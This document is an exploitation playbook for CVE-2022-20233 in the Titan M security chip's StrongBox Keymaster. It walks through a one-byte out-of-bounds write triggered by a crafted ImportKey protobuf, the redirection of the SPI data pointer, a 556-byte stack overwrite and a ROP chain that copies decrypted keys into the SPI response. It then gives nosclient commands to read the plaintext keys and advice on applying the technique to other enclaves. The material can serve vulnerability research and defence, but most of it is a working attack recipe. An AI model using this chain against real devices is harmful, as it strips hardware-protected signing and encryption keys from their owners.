# Technique: Secure Enclave 1-Byte OOB Write to ROP-Based Key Extraction via StrongBox Keymaster

CVE: CVE-2022-20233
Severity: P1 (cryptographic key material extraction, security processor code execution)

## Overview

1-byte out-of-bounds write in HSM/secure enclave Keymaster task `ImportKey` handler allows overwriting pointer in SPI data structure, redirecting where incoming Keymaster requests are stored. Despite minimal write control — value `0x01`, constrained offsets — static memory layout of Titan M enables hijacking execution flow. ROP chain then extracts StrongBox-protected cryptographic keys, defeating highest level of Android Keystore protection. Demonstrates that even single-byte heap/stack corruption with fixed value can be critical in memory-safe enclaves with static layouts and no ASLR.

## Indicators of Vulnerability

- Target device uses dedicated security processor (e.g., Titan M) implementing Android's StrongBox Keymaster API
- Keymaster task processes `DIGEST` or similar integer-parameterized tags without full range validation on all bytes
- Only lowest byte (or lowest N bits) of integer field validated before using as index into stack buffer
- Security processor has static memory layout (no ASLR, static stack/heap addresses) — observable via firmware analysis or emulation
- SPI bus communication between application processor and security chip accessible via debug interfaces (UART console, SuzyQable, or direct motherboard pin access)
- Device firmware extractable or available for offline analysis (enabling gadget enumeration for ROP chain)

## Exploitation Methodology

1. **Firmware acquisition and emulation setup**: Obtain Titan M firmware image. Load into emulation framework for fuzzing and static analysis:
 - Use AFL++ in Unicorn mode to fuzz Keymaster IPC interface under emulation
 - Emulation-based fuzzing reaches deep code paths that black-box fuzzing over live SPI bus cannot reliably exercise
 - Enumerate gadgets in firmware for ROP chain construction (Thumb/ARM gadgets)

2. **Trigger OOB write via `ImportKey`**: Send crafted `ImportKeyRequest` protobuf with `DIGEST` tag whose `integer` field is large enough that only low byte validates successfully, but full value is used as offset into stack buffer, writing `0x01` out of bounds:

   ```protobuf
   ImportKeyRequest {
     params {
       params { tag: ALGORITHM  integer: 4 }       // AES algorithm
       params { tag: DIGEST     integer: 40706 }   // Large value: low byte validates, full value writes OOB
     }
     symmetric_key { material: "<1h5\003H\232@\233" }  // 9-byte AES key material
   }
   ```

 Write changes one byte of pointer in `KEYMASTER_SPI_DATA` — flipping `0x192c8` to `0x101c8` — redirecting where next Keymaster request body is stored.

3. **Overwrite task stack with crafted payload**: Send Keymaster request body of 556+ bytes. With SPI data pointer redirected, request body is written into `idle` task's stack. At offset 556, place valid code address — overwrites return address, giving control of PC when task returns.

4. **Execute ROP chain for stack pivot and key leak**:

   ```asm
   ; Stack pivot gadget — repeat multiple times to slide SP into attacker-controlled memory:
   sub sp, #0x20; mov r4, r0; ldr r3, [r0]; add.w r5, r4, #0x70; ldr r3, [r3, #8]; blx r3;

   ; Final stage: overwrite the DestroyAttestationIds command handler pointer
   ; Chain a trampoline gadget that jumps into a memcpy call
   ; memcpy copies decrypted key material from Keymaster working memory into the SPI response buffer
   ```

 W^X protections prevent shellcode injection, making ROP required. Static memory layout (no ASLR, no heap — only static allocation) means gadget addresses and key buffer addresses are deterministic across resets.

5. **Trigger key decryption and extract via SPI response**:

   ```
   1. Read the target key blob from the Android filesystem (requires root or uid-level access)
   2. Send BeginOperation with the key blob → the Titan M decrypts the StrongBox key into working memory
   3. Execute the exploit (steps 2–4 above) → memcpy copies plaintext key material into the SPI response buffer
   4. Read the SPI response via nosclient (Titan M debug/communication client) to retrieve plaintext key bytes
   ```

6. **Reconnaissance and device interface enumeration**:

   ```bash
   # Enable SuzyQable debug interface on Pixel-class devices with Titan M
   fastboot oem citadel suzyq on
   # This exposes a UART console to the Titan M, enabling direct firmware interaction
   # Alternative: physical UART access via soldering to motherboard debug pins
   # Check firmware version via UART console output or fastboot response headers
   ```

## Example Requests and Responses

### Protobuf: OOB write trigger

```protobuf
ImportKeyRequest {
  params {
    params { tag: ALGORITHM  integer: 4 }       // AES (value 4 in KeymasterAlgorithm enum)
    params { tag: DIGEST     integer: 40706 }   // 0x9F02 — low byte 0x02 passes range check,
                                                 // but full 16-bit value is used as stack offset,
                                                 // writing 0x01 to address 0x1e21d (OOB)
  }
  symmetric_key { material: "<1h5\003H\232@\233" }  // Minimal valid symmetric key material
}
```

### ROP gadget chain (ARM Thumb)

```asm
; Gadget 1 — stack pivot: shifts SP to attacker-controlled buffer each iteration
sub sp, #0x20
mov r4, r0
ldr r3, [r0]          ; load next gadget address from attacker buffer
add.w r5, r4, #0x70   ; compute pointer into attacker buffer
ldr r3, [r3, #8]      ; dereference to next hop
blx r3                ; branch to next gadget

; Final stage gadget chain:
; 1. Overwrite DestroyAttestationIds handler pointer in Keymaster command dispatch table
; 2. Trampoline to memcpy(spi_response_buf, key_plaintext_addr, key_len)
;    spi_response_buf: address of SPI TX buffer (static, known from firmware)
;    key_plaintext_addr: address where BeginOperation stores decrypted key (static)
;    key_len: length of target key (e.g., 32 bytes for AES-256)
```

### Key extraction flow (nosclient)

```bash
# nosclient is the host-side tool for communicating with Titan M over SPI/USB
# Step 1: Initiate a BeginOperation — this causes Titan M to decrypt the key blob into memory
nosclient --send BeginOperation --keyblobfile /path/to/extracted.keyblob

# Step 2: Trigger exploit (via crafted ImportKey + stack overflow sequence)
nosclient --send ImportKey --payload oob_trigger.bin
nosclient --send RawRequest --payload rop_chain_556bytes.bin

# Step 3: Read SPI response buffer — contains memcpy'd plaintext key material
nosclient --recv > plaintext_key_response.bin
xxd plaintext_key_response.bin  # Inspect extracted key bytes
```

## Validation and Impact Demonstration

**CONFIRM** — Verify OOB write is occurring:
- Send `ImportKeyRequest` with `DIGEST integer: 40706`
- Observe crash or abnormal response from Titan M (UART console shows fault if debug enabled)
- Confirm via emulation: Unicorn-mode harness shows byte `0x01` written to `KEYMASTER_SPI_DATA + offset` outside intended buffer

**EXPLOIT** — Demonstrate execution control:
- Send 556-byte payload targeting `idle` task return address after triggering pointer redirection
- Confirm PC hijack via UART console output or emulation trace showing instruction pointer at attacker-controlled address
- Execute ROP chain stack pivot; confirm SP lands in attacker-controlled memory

**POC** — Key extraction:
- Load known StrongBox key blob (generated via Android Keystore API with `setIsStrongBoxBacked(true)`)
- Send `BeginOperation` with blob to decrypt key into Titan M working memory
- Execute full chain: OOB write → pointer corruption → stack overflow → ROP → memcpy to SPI buffer
- Read SPI response via nosclient; compare extracted bytes to known plaintext key — they match
- Demonstrates complete bypass of StrongBox guarantee that key material never leaves secure enclave

**Impact this vulnerability class enables**:
- Extraction of any StrongBox-backed cryptographic key (signing keys, encryption keys, attestation keys)
- Bypass of Android hardware-backed key protection, highest tier of Android Keystore security
- Defeat of use-based key protections (e.g., keys intended to be non-exportable)
- Note: authentication-bound keys (`setUserAuthenticationRequired(true)`) have additional encryption layer derived from user's password — not extractable with this chain alone without also compromising auth credential

## Key Takeaways

- Partial validation of integer tag fields (validating only low byte) is common bit-width oversight in protobuf/IPC parsers. In constrained-memory firmware with static layouts, even 1-byte fixed-value write can be decisive because attacker-controlled field values dictate write offset.
- Target: any Keymaster or TEE IPC handler using integer parameter as index into fixed-size buffer. Fuzz with emulation (Unicorn + AFL++) — black-box over SPI bus has high latency and low code coverage.
- **Static layout is force multiplier**: No ASLR + static allocation + hardcoded stack canary values means once write primitive confirmed, gadget addresses and key buffer locations are deterministic. Single gadget enumeration pass over firmware image sufficient to build reliable ROP chain.
- **Realistic severity: P1.** Requires root access (to use nosclient and access key blobs) OR physical SPI bus access — well within scope for device security assessments and APT actors with physical access.
- **Generalizes** to any embedded HSM or secure enclave with: (a) IPC handler using attacker-supplied integers as buffer offsets without full range validation, (b) static memory layout enabling deterministic exploitation, and (c) memcpy-class gadget reachable from available ROP gadget set.
